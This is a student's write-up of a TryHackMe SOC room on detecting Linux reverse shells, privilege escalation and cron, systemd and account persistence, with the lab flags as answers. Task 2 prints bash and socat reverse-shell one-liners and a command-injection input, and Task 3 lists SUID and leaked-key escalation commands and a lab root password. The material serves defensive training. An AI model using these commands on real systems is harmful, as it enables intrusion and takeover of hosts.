<!-- viz:banner -->
<p align="center">
  <img src="../../../../../assets/banners/tryhackme-modules-soc-level-1-10-linux-security-monitoring-04-linux-threat-detection-3.svg" alt="Linux Threat Detection 3 banner" width="100%">
</p>
<!-- /viz:banner -->

# TryHackMe Room: Linux Threat Detection 3

**Path:** SOC Level 1  
**Module Type:** Concept + Practical (Persistence Detection)  
**Difficulty:** Intermediate  
**Status:** Completed  

<!-- viz:icons -->
<p align="center">
  <a href="https://tryhackme.com/room/linuxthreatdetection3"><img src="https://cdn-images.tryhackme.com/room-icons/678ecc92c80aa206339f0f23-1757950688763" width="110" alt="Linux Threat Detection 3 room icon"></a>
</p>
<p align="center">
  <a href="https://tryhackme.com/room/linuxthreatdetection3"><img src="https://img.shields.io/badge/TryHackMe-Open%20room-c11111?style=for-the-badge" alt="TryHackMe: Open room"></a>
  <img src="https://img.shields.io/badge/Difficulty-Medium-d97706?style=for-the-badge" alt="Difficulty: Medium">
</p>
<!-- /viz:icons -->

---

# Summary

This room covers **hands-on targeted attacks**: reverse shells, privilege escalation and persistence on Linux.

It covers:

- Reverse shell commands and detection
- Detecting escalation through surrounding events
- Cron and systemd persistence
- Backdoor users and SSH keys
- Why Linux is a valuable target

> A reverse shell means a **person is now at the keyboard**

---

# Rooms in This Module

| Order | Section | Primary Focus | Status |
|------|--------|--------------|--------|
| 1 | Introduction | Room goals | ✔ |
| 2 | Reverse Shells | Detection | ✔ |
| 3 | Privilege Escalation | Detection | ✔ |
| 4 | Startup Persistence | Cron and systemd | ✔ |
| 5 | Account Persistence | Users and keys | ✔ |
| 6 | Targeted Attacks and Recap | Impact | ✔ |
| 7 | Conclusion | Recap | ✔ |

---

# Key Concepts Covered

- bash, socat and Python reverse shells
- SUID, exploits and exposed credentials
- Persistence file locations
- Limits of process logging

---

<!-- viz:diagram -->
# At a Glance

```mermaid
flowchart LR
    n0("Reverse shell")
    n1("Privilege escalation")
    n2("Persistence")
    n3("Long-term access")
    n0 --> n1
    n1 --> n2
    n2 --> n3
    classDef c0 fill:#8250df,stroke:#4c2889,stroke-width:2px,color:#ffffff
    classDef c1 fill:#1f6feb,stroke:#0b3d91,stroke-width:2px,color:#ffffff
    classDef c2 fill:#0e8a8a,stroke:#075e5e,stroke-width:2px,color:#ffffff
    classDef c3 fill:#2ea44f,stroke:#165c2b,stroke-width:2px,color:#ffffff
    classDef c4 fill:#bf8700,stroke:#7d5800,stroke-width:2px,color:#ffffff
    classDef c5 fill:#d1242f,stroke:#82071e,stroke-width:2px,color:#ffffff
    class n0 c0
    class n1 c2
    class n2 c3
    class n3 c5
```

```mermaid
%%{init: {"theme": "base", "themeVariables": {"git0": "#111827", "gitBranchLabel0": "#ffffff", "cScale0": "#6d28d9", "cScaleLabel0": "#ffffff", "cScaleInv0": "#6d28d9", "cScale1": "#1d4ed8", "cScaleLabel1": "#ffffff", "cScaleInv1": "#1d4ed8", "cScale2": "#0f766e", "cScaleLabel2": "#ffffff", "cScaleInv2": "#0f766e", "cScale3": "#15803d", "cScaleLabel3": "#ffffff", "cScaleInv3": "#15803d", "cScale4": "#a16207", "cScaleLabel4": "#ffffff", "cScaleInv4": "#a16207", "cScale5": "#c2410c", "cScaleLabel5": "#ffffff", "cScaleInv5": "#c2410c", "cScale6": "#b91c1c", "cScaleLabel6": "#ffffff", "cScaleInv6": "#b91c1c", "cScale7": "#be185d", "cScaleLabel7": "#ffffff", "cScaleInv7": "#be185d", "cScale8": "#7e22ce", "cScaleLabel8": "#ffffff", "cScaleInv8": "#7e22ce", "cScale9": "#4338ca", "cScaleLabel9": "#ffffff", "cScaleInv9": "#4338ca", "cScale10": "#0369a1", "cScaleLabel10": "#ffffff", "cScaleInv10": "#0369a1", "cScale11": "#4d7c0f", "cScaleLabel11": "#ffffff", "cScaleInv11": "#4d7c0f"}}}%%
mindmap
  root((Linux Threat Detection 3))
    Introduction
      Room goals
    Reverse Shells
      Detection
    Privilege Escalation
      Detection
    Startup Persistence
      Cron and systemd
    Account Persistence
      Users and keys
    Targeted Attacks and Recap
      Impact
    Conclusion
      Recap
```

---
<!-- /viz:diagram -->

# Room Notes & Task Breakdown

---

## Task 2: Reverse Shells

**Room Objective:**  
Spot a reverse shell and find its origin.

---

### Key Learning

- A reverse shell connects from victim to attacker
- bash, socat and Python can all create one
- Walk the tree to the exploited application

---

```bash
bash -i >& /dev/tcp/10.10.10.10/1337 0>&1
socat TCP:10.20.20.20:2525 EXEC:'bash',pty,stderr,setsid,sigint,sane
```

Python can do the same with a socket and `pty.spawn`. Find the command with `ausearch -i -x socat`, walk up to the parent, then list its children to see what the attacker did.

---

Outbound connections are usually allowed, and web exploits give a poor, non-interactive channel, so the attacker upgrades. Shell processes with a web application as ancestor are the strongest sign.

---

### Q1: Run 127.0.0.1 && whoami in the TryPingMe web app. What output do you see after the ping results?

`svctrypingme`

> [!NOTE]
> **Explanation:**  
> The injected command runs as the service account.

---

### Q2: Try spawning a reverse shell to "attacker.thm". What is the flag returned in the TryPingMe response?

`THM{revshells_practitioner!}`

> [!NOTE]
> **Explanation:**  
> Done against the lab app with an imaginary address.

---

### Q3: Which IP spawned a similar reverse shell via the TryPingMe app?

`10.14.105.255`

> [!NOTE]
> **Explanation:**  
> Source tied to the shell in the scenario evidence.

---

### Insight

> [!TIP]
> A web service should not be spawning an interactive shell

---

### Common Struggles

> [!WARNING]
> - Recognising only the bash form

---

## Task 3: Privilege Escalation

**Room Objective:**  
Find how the attacker became root.

---

### Key Learning

- Detect discovery before and the user change after
- Old kernels, SUID files and leaked keys are routes
- Success shows as a change of user

---

| Discovery finding | Possible escalation |
|------------------|---------------------|
| Old kernel or distribution | Public exploit such as PwnKit |
| SUID `env` | `/bin/env /bin/bash -p` |
| Readable private key | `ssh root@127.0.0.1 -i <key>` |

There are too many methods to write a rule for each. Watch for the discovery before and compare the effective user before and after.

---

The method varies too much to signature, but the result is constant: a process tree where the effective user suddenly becomes root.

---

### Q1: Which command line was used to look for the "pass" keyword in files?

`grep -iR pass .`

> [!NOTE]
> **Explanation:**  
> Recursive, case insensitive search for passwords.

---

### Q2: Which command line was used to escalate privileges to root?

`su root`

> [!NOTE]
> **Explanation:**  
> No exploit needed once the password was found.

---

### Q3: Looking at the detected .env file, what was the root password?

`nGql1pQkGa`

> [!NOTE]
> **Explanation:**  
> Lab credential stored in plain text.

---

### Insight

> [!TIP]
> Watch for the moment `uid` changes

---

### Common Struggles

> [!WARNING]
> - Looking only for known exploit names

---

## Task 4: Startup Persistence

**Room Objective:**  
Find persistence that survives a reboot.

---

### Key Learning

- Cron and systemd are plain files that can be watched
- Monitor cron paths and unit folders
- `crontab -e` and `systemctl enable` are signals

---

| Method | Watch |
|-------|-------|
| Cron | `/etc/crontab`, `/etc/cron.d*`, `/var/spool/cron/*` |
| systemd | `/etc/systemd/system/`, `/lib/systemd/system/` |
| Commands | `crontab -e`, `systemctl enable` or `start` |

```bash
ausearch -i -f /etc/systemd
ausearch -i -x crontab
```

---

Fake descriptions and trusted sounding names are common, so the `ExecStart` path or cron command is what to judge.

---

### Q1: What flag did you get after running the malware persisting as a service?

`THM{hidden_penguin!}`

> [!NOTE]
> **Explanation:**  
> Found via the service file, then run in the lab.

---

### Q2: What flag did you get after running the malware persisting as a cron job?

`THM{ressurect_on_reboot!}`

> [!NOTE]
> **Explanation:**  
> Found via the cron entry. The spelling is as the flag gives it.

---

### Insight

> [!TIP]
> Read what runs, not what it is called

---

### Common Struggles

> [!WARNING]
> - Checking cron but not systemd

---

## Task 5: Account Persistence

**Room Objective:**  
Find access that needs no malware.

---

### Key Learning

- Extra users and SSH keys give access without malware
- New sudo users appear in `auth.log`
- Watch `authorized_keys` for changes

---

```bash
grep -E 'useradd|usermod' /var/log/auth.log
ausearch -i -f /.ssh/authorized_keys
```

`echo` is a shell builtin, so a key added with it appears only as `bash`. Watching the **file** is more reliable than watching commands. Application level backdoors, such as a web shell in a CMS, may not appear in system logs at all.

---

Because nothing malicious is running, antivirus finds nothing. Reviewing accounts and key files is the only way.

---

### Q1: Which user was created and added to the sudo group?

`koichi`

> [!NOTE]
> **Explanation:**  
> From the authentication log.

---

### Q2: Which file was changed to allow SSH key persistence?

`/root/.ssh/authorized_keys`

> [!NOTE]
> **Explanation:**  
> A key here allows direct root login.

---

### Insight

> [!TIP]
> Access can persist with no malware at all

---

### Common Struggles

> [!WARNING]
> - Looking for a process that was never logged

---

## Task 6: Targeted Attacks and Recap

**Room Objective:**  
See why Linux matters even in Windows networks.

---

### Key Learning

- Linux is an entry point, espionage target and ransomware target
- Hypervisors make ransomware impact larger
- Linux monitoring is often missing

---

Linux often runs firewalls, web and mail servers and hypervisors. It can be the way into a corporate network, a target for espionage, or the point where ransomware hits many virtual machines at once.

---

### Q1: Does Linux ransomware exist and impact organizations worldwide? (Yea/Nay)

`Yea`

> [!NOTE]
> **Explanation:**  
> Hypervisors are a prime target.

---

### Q2: Should you learn Linux threats even if working with Windows? (Yea/Nay)

`Yea`

> [!NOTE]
> **Explanation:**  
> Most networks are mixed.

---

### Insight

> [!TIP]
> A password in a `.env` file turned a service account into root with one ordinary command

---

### Common Struggles

> [!WARNING]
> - Checking cron but not systemd
> - Looking for an `echo` process that was never logged
> - Expecting escalation to always involve an exploit

---

# Tools / Technologies Introduced

- auditd, ausearch
- socat
- cron, systemd

---

# Linux Persistence Cheat Sheet

| Mechanism | Check |
|----------|-------|
| Cron | Cron folders and user crontabs |
| Service | Unit files |
| User | `useradd`, `usermod` |
| SSH key | `authorized_keys` changes |

---

# Reflection

I now check several persistence places even after finding one.

> **Shell → Root → Persist**

### From a SOC / DFIR POV

> [!IMPORTANT]
> - Rotate any password found in files on the host
> - Remove every key and account, then verify after a reboot
> - If malware returns, look at the public facing application
